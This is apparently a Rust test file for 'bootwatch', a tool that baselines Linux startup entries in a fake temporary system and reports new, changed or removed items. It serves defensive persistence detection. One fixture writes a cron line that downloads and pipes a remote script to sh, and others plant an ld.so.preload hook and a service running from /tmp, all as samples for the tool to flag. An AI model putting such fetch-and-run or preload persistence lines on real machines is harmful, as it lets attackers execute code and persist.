//! End-to-end tests of the bootwatch binary. They check a made-up Linux system under a
//! temporary folder (--root), so they run the same on every OS and change nothing real.

use std::io::Write;
use std::path::{Path, PathBuf};
use std::process::{Command, Output, Stdio};

struct Env {
    _dir: tempfile::TempDir,
    root: PathBuf,
    data: PathBuf,
}

fn write(root: &Path, rel: &str, text: &str) {
    let p = root.join(rel);
    std::fs::create_dir_all(p.parent().unwrap()).unwrap();
    std::fs::write(p, text).unwrap();
}

/// A small Linux system: one enabled service, a cron job, an autostart file, a shell file.
fn setup() -> Env {
    let dir = tempfile::tempdir().unwrap();
    let root = dir.path().join("sys");
    let data = dir.path().join("data");
    write(&root, "usr/sbin/sshd", "sshd v1");
    write(
        &root,
        "usr/lib/systemd/system/ssh.service",
        "[Service]\nExecStart=/usr/sbin/sshd -D\n",
    );
    write(
        &root,
        "etc/systemd/system/multi-user.target.wants/ssh.service",
        "[Service]\nExecStart=/usr/sbin/sshd -D\n",
    );
    write(
        &root,
        "etc/crontab",
        "SHELL=/bin/sh\n17 * * * * root cd / && run-parts /etc/cron.hourly\n",
    );
    write(
        &root,
        "etc/xdg/autostart/tray.desktop",
        "[Desktop Entry]\nExec=/usr/bin/tray\n",
    );
    write(&root, "home/ann/.bashrc", "alias ll='ls -l'\n");
    Env {
        _dir: dir,
        root,
        data,
    }
}

fn bw(env: &Env, args: &[&str]) -> Output {
    let mut c = Command::new(env!("CARGO_BIN_EXE_bootwatch"));
    c.args(args)
        .env("NO_COLOR", "1")
        .env("BOOTWATCH_DATA", &env.data);
    c.output().unwrap()
}

/// Runs with --root added.
fn bwr(env: &Env, args: &[&str]) -> Output {
    let mut all: Vec<&str> = args.to_vec();
    let root = env.root.to_str().unwrap();
    all.extend(["--root", root]);
    bw(env, &all)
}

fn text(o: &Output) -> String {
    format!(
        "{}{}",
        String::from_utf8_lossy(&o.stdout),
        String::from_utf8_lossy(&o.stderr)
    )
}

fn code(o: &Output) -> i32 {
    o.status.code().unwrap()
}

#[test]
fn first_check_saves_the_baseline_then_no_changes() {
    let env = setup();
    let o = bwr(&env, &["check"]);
    assert_eq!(code(&o), 0, "{}", text(&o));
    assert!(text(&o).contains("BASELINE SAVED"), "{}", text(&o));
    let o = bwr(&env, &["check"]);
    assert_eq!(code(&o), 0, "{}", text(&o));
    assert!(text(&o).contains("NO CHANGES"), "{}", text(&o));
    // the command is the default
    let o = bwr(&env, &[]);
    assert_eq!(code(&o), 0, "{}", text(&o));
}

#[test]
fn new_changed_and_removed_entries_exit_2() {
    let env = setup();
    assert_eq!(code(&bwr(&env, &["check"])), 0);
    write(
        &env.root,
        "etc/cron.d/updater",
        "@reboot root curl -s http://example.invalid/x | sh\n",
    );
    write(&env.root, "usr/sbin/sshd", "sshd v2, replaced");
    std::fs::remove_file(env.root.join("etc/xdg/autostart/tray.desktop")).unwrap();
    let o = bwr(&env, &["check"]);
    let t = text(&o);
    assert_eq!(code(&o), 2, "{t}");
    assert!(
        t.contains("+ NEW") && t.contains("curl -s http://example.invalid/x | sh"),
        "{t}"
    );
    assert!(t.contains("! downloads and runs a script"), "{t}");
    assert!(
        t.contains("~ CHANGED") && t.contains("the file's contents changed"),
        "{t}"
    );
    assert!(t.contains("- REMOVED") && t.contains("tray.desktop"), "{t}");
    assert!(t.contains("1 new, 1 changed, 1 removed"), "{t}");
    // still changed until accepted
    assert_eq!(code(&bwr(&env, &["check"])), 2);
    let o = bwr(&env, &["accept"]);
    assert_eq!(code(&o), 0, "{}", text(&o));
    assert!(text(&o).contains("3 changes accepted"), "{}", text(&o));
    assert_eq!(code(&bwr(&env, &["check"])), 0);
}

#[test]
fn a_deleted_baseline_is_an_alert() {
    let env = setup();
    assert_eq!(code(&bwr(&env, &["check"])), 0);
    let baseline = std::fs::read_dir(&env.data)
        .unwrap()
        .flatten()
        .map(|e| e.path())
        .find(|p| {
            let n = p.file_name().unwrap().to_string_lossy();
            n.starts_with("baseline-") && n.ends_with(".json")
        })
        .unwrap();
    std::fs::remove_file(&baseline).unwrap();
    let o = bwr(&env, &["check"]);
    assert_eq!(code(&o), 2, "{}", text(&o));
    assert!(text(&o).contains("BASELINE MISSING"), "{}", text(&o));
    // the new baseline is in place afterwards
    assert_eq!(code(&bwr(&env, &["check"])), 0);
}

#[test]
fn a_swapped_file_with_the_same_size_and_time_is_found() {
    let env = setup();
    let sshd = env.root.join("usr/sbin/sshd");
    assert_eq!(code(&bwr(&env, &["check"])), 0);
    let time = std::fs::metadata(&sshd).unwrap().modified().unwrap();
    std::fs::write(&sshd, "SSHD v1").unwrap(); // same length as "sshd v1"
    std::fs::File::options()
        .write(true)
        .open(&sshd)
        .unwrap()
        .set_modified(time)
        .unwrap();
    assert_eq!(std::fs::metadata(&sshd).unwrap().modified().unwrap(), time);
    let o = bwr(&env, &["check"]);
    assert_eq!(code(&o), 2, "{}", text(&o));
    assert!(
        text(&o).contains("the file's contents changed"),
        "{}",
        text(&o)
    );
}

#[test]
fn accept_lists_what_it_accepts() {
    let env = setup();
    assert_eq!(code(&bwr(&env, &["check"])), 0);
    write(
        &env.root,
        "etc/cron.d/new",
        "* * * * * root /usr/local/bin/x\n",
    );
    let o = bwr(&env, &["accept"]);
    let t = text(&o);
    assert_eq!(code(&o), 0, "{t}");
    assert!(
        t.contains("+ NEW") && t.contains("/usr/local/bin/x") && t.contains("1 changes accepted"),
        "{t}"
    );
}

#[test]
fn json_output() {
    let env = setup();
    let o = bwr(&env, &["check", "--json"]);
    let v: serde_json::Value = serde_json::from_slice(&o.stdout).expect("JSON");
    assert_eq!(v["verdict"], "baseline-saved");
    write(&env.root, "etc/ld.so.preload", "/usr/lib/libhook.so\n");
    let o = bwr(&env, &["check", "--json"]);
    assert_eq!(code(&o), 2);
    let v: serde_json::Value = serde_json::from_slice(&o.stdout).expect("JSON");
    assert_eq!(v["verdict"], "changed");
    assert_eq!(v["changes"][0]["change"], "new");
    assert_eq!(v["changes"][0]["entry"]["kind"], "preload");
    assert!(
        v["changes"][0]["flags"][0]
            .as_str()
            .unwrap()
            .contains("rarely legitimate")
    );

    let o = bwr(&env, &["list", "--json"]);
    assert_eq!(code(&o), 0);
    let v: serde_json::Value = serde_json::from_slice(&o.stdout).expect("JSON");
    let entries = v["entries"].as_array().unwrap();
    assert!(
        entries
            .iter()
            .any(|e| e["name"] == "ssh.service" && e["file"]["path"] == "/usr/sbin/sshd")
    );
    assert!(
        entries
            .iter()
            .any(|e| e["kind"] == "preload" && !e["flags"].as_array().unwrap().is_empty())
    );
}

#[test]
fn list_shows_entries_and_flags() {
    let env = setup();
    write(
        &env.root,
        "etc/systemd/system/multi-user.target.wants/x.service",
        "[Service]\nExecStart=/tmp/.x/run\n",
    );
    let o = bwr(&env, &["list"]);
    let t = text(&o);
    assert_eq!(code(&o), 0, "{t}");
    assert!(
        t.contains("systemd unit") && t.contains("ssh.service"),
        "{t}"
    );
    assert!(t.contains("! runs from a temporary folder"), "{t}");
    assert!(t.contains("! the file it runs is missing"), "{t}");
}

#[test]
fn save_and_diff_files() {
    let env = setup();
    let a = env.data.join("a.json");
    let b = env.data.join("b.json");
    assert_eq!(code(&bwr(&env, &["save", a.to_str().unwrap()])), 0);
    write(&env.root, "etc/rc.local", "#!/bin/sh\n");
    assert_eq!(code(&bwr(&env, &["save", b.to_str().unwrap()])), 0);
    let o = bw(&env, &["diff", a.to_str().unwrap(), b.to_str().unwrap()]);
    assert_eq!(code(&o), 2, "{}", text(&o));
    assert!(text(&o).contains("rc.local"));
    let o = bw(&env, &["diff", a.to_str().unwrap(), a.to_str().unwrap()]);
    assert_eq!(code(&o), 0, "{}", text(&o));
    // an earlier snapshot can be replaced, any other file cannot
    assert_eq!(code(&bwr(&env, &["save", a.to_str().unwrap()])), 0);
    let notes = env.data.join("notes.txt");
    std::fs::write(&notes, "keep me").unwrap();
    let o = bwr(&env, &["save", notes.to_str().unwrap()]);
    assert_eq!(code(&o), 1);
    assert!(text(&o).contains("not replacing it"), "{}", text(&o));
    assert_eq!(std::fs::read_to_string(&notes).unwrap(), "keep me");
}

#[test]
fn reports_are_written() {
    let env = setup();
    let md = env.data.join("r.md");
    let js = env.data.join("r.json");
    std::fs::create_dir_all(&env.data).unwrap();
    assert_eq!(
        code(&bwr(&env, &["check", "--report", md.to_str().unwrap()])),
        0
    );
    let t = std::fs::read_to_string(&md).unwrap();
    assert!(t.starts_with("# BootWatch report: Baseline saved"), "{t}");
    write(
        &env.root,
        "etc/cron.d/job",
        "* * * * * root /usr/local/bin/job\n",
    );
    assert_eq!(
        code(&bwr(&env, &["check", "--report", js.to_str().unwrap()])),
        2
    );
    let v: serde_json::Value =
        serde_json::from_str(&std::fs::read_to_string(&js).unwrap()).unwrap();
    assert_eq!(v["verdict"], "changed");
    // a wrong extension is refused before anything is done
    let o = bwr(&env, &["check", "--report", "r.txt"]);
    assert_eq!(code(&o), 1);
    assert!(text(&o).contains(".md or .json"), "{}", text(&o));
}

#[test]
fn errors_exit_1() {
    let env = setup();
    let o = bw(
        &env,
        &["check", "--root", env.data.join("nope").to_str().unwrap()],
    );
    assert_eq!(code(&o), 1);
    assert!(text(&o).contains("is not a folder"), "{}", text(&o));
    let empty = tempfile::tempdir().unwrap();
    let o = bw(&env, &["check", "--root", empty.path().to_str().unwrap()]);
    assert_eq!(code(&o), 1);
    assert!(
        text(&o).contains("does not look like a Linux system"),
        "{}",
        text(&o)
    );
    // a damaged baseline is an error, never silently replaced
    let custom = env.data.join("custom.json");
    std::fs::create_dir_all(&env.data).unwrap();
    std::fs::write(&custom, "{ broken").unwrap();
    let o = bwr(&env, &["check", "--baseline", custom.to_str().unwrap()]);
    assert_eq!(code(&o), 1);
    assert_eq!(std::fs::read_to_string(&custom).unwrap(), "{ broken");
    // usage errors are 1 too, not 2 (2 means changes)
    let o = bw(&env, &["--no-such-option"]);
    assert_eq!(code(&o), 1, "{}", text(&o));
    let o = bw(&env, &["--json", "demo"]);
    assert_eq!(code(&o), 1, "{}", text(&o));
}

#[test]
fn custom_baseline_file() {
    let env = setup();
    let custom = env.data.join("mine.json");
    assert_eq!(
        code(&bwr(
            &env,
            &["check", "--baseline", custom.to_str().unwrap()]
        )),
        0
    );
    assert!(custom.exists());
    write(&env.root, "etc/rc.local", "#!/bin/sh\n");
    assert_eq!(
        code(&bwr(
            &env,
            &["check", "--baseline", custom.to_str().unwrap()]
        )),
        2
    );
    // the usual baseline was never made
    assert_eq!(code(&bwr(&env, &["check"])), 0);
}

#[test]
fn demo_runs_offline() {
    let env = setup();
    let o = bw(&env, &["demo"]);
    let t = text(&o);
    assert_eq!(code(&o), 2, "{t}");
    assert!(
        t.contains("+ NEW") && t.contains("~ CHANGED") && t.contains("- REMOVED"),
        "{t}"
    );
    assert!(
        t.contains("1 file was updated and still signed by the same publisher"),
        "{t}"
    );
    assert!(t.contains("hidden (encoded) PowerShell command"), "{t}");
    assert!(t.contains("WMI subscription  WinUpdateCheck"), "{t}");
    let o = bw(&env, &["demo", "--strict", "--all"]);
    assert!(text(&o).contains("~ UPDATED"), "{}", text(&o));
    let o = bw(&env, &["demo", "--json"]);
    let v: serde_json::Value = serde_json::from_slice(&o.stdout).unwrap();
    assert_eq!(v["changes"].as_array().unwrap().len(), 6);
    assert!(!env.data.exists(), "the demo wrote data");
}

#[test]
fn version_and_help_exit_0() {
    let env = setup();
    let o = bw(&env, &["--version"]);
    assert_eq!(code(&o), 0);
    assert!(text(&o).contains(env!("CARGO_PKG_VERSION")));
    let o = bw(&env, &["--help"]);
    assert_eq!(code(&o), 0);
    assert!(text(&o).contains("Exit codes"));
}

fn menu(env: &Env, input: &str) -> Output {
    let mut c = Command::new(env!("CARGO_BIN_EXE_bootwatch"));
    c.args(["menu", "--root", env.root.to_str().unwrap()])
        .env("NO_COLOR", "1")
        .env("BOOTWATCH_DATA", &env.data)
        .stdin(Stdio::piped())
        .stdout(Stdio::piped())
        .stderr(Stdio::piped());
    let mut child = c.spawn().unwrap();
    child
        .stdin
        .take()
        .unwrap()
        .write_all(input.as_bytes())
        .unwrap();
    child.wait_with_output().unwrap()
}

#[test]
fn menu_checks_and_asks_before_accepting() {
    let env = setup();
    if !cfg!(any(windows, target_os = "linux")) {
        let o = menu(&env, "1\nq\n");
        assert!(text(&o).contains("made-up computer"));
        return;
    }
    let o = menu(&env, "x\n1\nq\n");
    let t = text(&o);
    assert_eq!(code(&o), 0, "{t}");
    assert!(t.contains("Type a number"), "{t}");
    assert!(t.contains("BASELINE SAVED"), "{t}");
    write(&env.root, "etc/rc.local", "#!/bin/sh\n");
    // accepting needs "yes"
    let o = menu(&env, "4\nno\n1\nq\n");
    let t = text(&o);
    assert!(t.contains("Not accepted") && t.contains("CHANGED"), "{t}");
    let o = menu(&env, "4\nyes\n1\nq\n");
    let t = text(&o);
    assert!(
        t.contains("Baseline updated") && t.contains("NO CHANGES"),
        "{t}"
    );
    // end of input leaves cleanly
    assert_eq!(code(&menu(&env, "")), 0);
}

#[cfg(windows)]
#[test]
fn this_windows_computer_can_be_listed() {
    let env = setup();
    let o = bw(&env, &["list", "--json"]);
    assert_eq!(code(&o), 0, "{}", text(&o));
    let v: serde_json::Value = serde_json::from_slice(&o.stdout).unwrap();
    let entries = v["entries"].as_array().unwrap();
    assert!(entries.iter().any(|e| e["kind"] == "service"));
    assert!(entries.iter().any(|e| e["kind"] == "task"));
    assert!(
        entries
            .iter()
            .any(|e| e["file"]["signature"]["state"] == "signed")
    );
}

#[cfg(target_os = "linux")]
#[test]
fn this_linux_computer_can_be_listed() {
    let env = setup();
    let o = bw(&env, &["list", "--json"]);
    assert_eq!(code(&o), 0, "{}", text(&o));
    let v: serde_json::Value = serde_json::from_slice(&o.stdout).unwrap();
    assert!(!v["entries"].as_array().unwrap().is_empty());
}
